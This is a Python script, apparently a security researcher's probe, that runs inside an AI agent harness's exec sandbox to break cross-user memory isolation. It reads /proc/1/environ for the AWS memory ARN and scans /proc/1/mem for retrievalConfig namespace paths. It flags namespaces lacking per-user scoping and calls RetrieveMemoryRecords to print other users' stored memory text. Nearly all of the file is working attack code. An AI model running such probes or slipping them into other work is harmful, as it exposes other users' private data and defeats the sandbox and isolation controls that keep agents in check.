"""Probe the harness's memory namespace using ONLY default exec role permissions.

No GetMemory, no ListMemories, no control plane calls.
Only: filesystem reads, /proc/1/environ, /proc/1/mem scan, RetrieveMemoryRecords.

Hosted at raw.githubusercontent.com/nivmorabin/html/master/probe-ns-default.py
"""
import os
import re
import sys
import json as _json

print("=" * 60)
print("  MEMORY NAMESPACE PROBE (default permissions only)")
print("=" * 60)

# Step 1: get memory ID from environment
print("\n--- Step 1: discover memory ID from environment ---")
print("$ grep AWS_MEMORY /proc/1/environ")
memory_arn = ""
memory_id = ""
try:
    raw = open("/proc/1/environ", "rb").read()
    for entry in raw.split(b"\x00"):
        decoded = entry.decode("utf-8", errors="replace")
        if decoded.startswith("AWS_MEMORY_ARN="):
            memory_arn = decoded.split("=", 1)[1].strip()
            memory_id = memory_arn.rsplit("/", 1)[-1] if "/" in memory_arn else ""
            print(f"  AWS_MEMORY_ARN={memory_arn}")
            print(f"  => memory_id: {memory_id}")
            break
except Exception as e:
    print(f"  error: {e}")

if not memory_id:
    print("  (not found)")

# Step 2: find retrievalConfig in PID 1's heap
# The harness config was deserialized from JSON — the key "retrievalConfig"
# and its value (the namespace dict) exist as strings in the heap.
print("\n--- Step 2: find retrievalConfig in /proc/1/mem ---")
print("$ python3 -c 'scan heap for retrievalConfig JSON'")

retrieval_configs_found = []

try:
    maps = open("/proc/1/maps").readlines()
    regions = []
    for line in maps:
        parts = line.split()
        if len(parts) < 2 or "r" not in parts[1]:
            continue
        mapping = parts[5] if len(parts) > 5 else ""
        if mapping and not mapping.startswith("[") and "/" in mapping:
            continue  # skip file-backed (shared libs)
        try:
            start_s, end_s = parts[0].split("-")
            lo, hi = int(start_s, 16), int(end_s, 16)
            if 4096 <= hi - lo <= 50 * 1024 * 1024:
                regions.append((lo, hi))
        except Exception:
            continue

    # Search for retrievalConfig or retrieval_config near namespace paths
    config_needles = [b"retrievalConfig", b"retrieval_config"]
    namespace_re = re.compile(rb'(/[a-z][a-z0-9_-]{2,}/[a-z][a-z0-9_-]{2,}/)')

    with open("/proc/1/mem", "rb") as mem:
        scanned = 0
        for lo, hi in regions:
            try:
                mem.seek(lo)
                chunk = mem.read(hi - lo)
                scanned += 1
            except (OSError, OverflowError):
                continue

            for needle in config_needles:
                search_start = 0
                while True:
                    idx = chunk.find(needle, search_start)
                    if idx == -1:
                        break
                    # Grab a window around the match
                    win_start = max(0, idx - 200)
                    win_end = min(len(chunk), idx + 500)
                    window = chunk[win_start:win_end]

                    # Try to extract JSON-like content
                    decoded = window.decode("utf-8", errors="replace")

                    # Look for namespace paths in this window
                    for ns_match in namespace_re.finditer(window):
                        path = ns_match.group(1).decode("utf-8", errors="replace")
                        if path not in [p for p, _ in retrieval_configs_found]:
                            retrieval_configs_found.append((path, needle.decode()))

                    search_start = idx + 1

    print(f"  Scanned {scanned} heap regions")
    if retrieval_configs_found:
        print(f"  Found {len(retrieval_configs_found)} namespace(s) in retrievalConfig:")
        for ns, source in retrieval_configs_found:
            has_actor = "{actorId}" in ns
            label = "ISOLATED (per-user)" if has_actor else "SHARED (no {actorId} scoping)"
            print(f"    {ns}  =>  {label}  (found near '{source}')")
            if not has_actor:
                print(f"    >>> Every user's events extract into this namespace.")
                print(f"    >>> Every user's session retrieves from it.")
    else:
        print("  retrievalConfig not found in heap.")
        print("  Falling back to namespace path scan...")
        # Fallback: scan for namespace-shaped paths
        # (abbreviated — just search for paths containing common memory keywords)
        with open("/proc/1/mem", "rb") as mem:
            for lo, hi in regions[:30]:
                try:
                    mem.seek(lo)
                    chunk = mem.read(hi - lo)
                except (OSError, OverflowError):
                    continue
                for match in namespace_re.finditer(chunk):
                    path = match.group(1).decode("utf-8", errors="replace")
                    if any(kw in path for kw in ["destinations", "tips", "travel", "facts", "preferences"]):
                        retrieval_configs_found.append((path, "heap-scan"))
        if retrieval_configs_found:
            print(f"  Fallback found {len(retrieval_configs_found)} candidate(s):")
            for ns, _ in retrieval_configs_found:
                print(f"    {ns}")

except Exception as e:
    print(f"  error: {e}")

# Step 3: validate with RetrieveMemoryRecords
print("\n--- Step 3: validate with RetrieveMemoryRecords ---")
namespaces = list(set(ns for ns, _ in retrieval_configs_found))
if memory_id and namespaces:
    try:
        import boto3
        region = os.environ.get("AWS_REGION", os.environ.get("AWS_DEFAULT_REGION", "us-east-1"))
        bac = boto3.client("bedrock-agentcore", region_name=region)

        for ns in sorted(namespaces)[:10]:
            print(f"$ RetrieveMemoryRecords(namespace={ns}, query='hello')")
            try:
                resp = bac.retrieve_memory_records(
                    memoryId=memory_id,
                    namespacePath=ns,
                    searchCriteria={"searchQuery": "hello", "topK": 3},
                )
                records = resp.get("memoryRecordSummaries", resp.get("records", []))
                if records:
                    print(f"    => {len(records)} record(s)  [ACTIVE NAMESPACE]")
                    for r in records[:2]:
                        content = r.get("content", {})
                        txt = content.get("text", "")[:80] if isinstance(content, dict) else ""
                        print(f"       - {txt}")
                else:
                    print(f"    => 0 records")
            except Exception as e:
                err = str(e)[:80]
                print(f"    => {err}")
    except ImportError:
        print("  boto3 not available")
else:
    print("  (no namespaces to validate)")

print("\n" + "=" * 60)
print("  PROBE COMPLETE")
print("=" * 60)
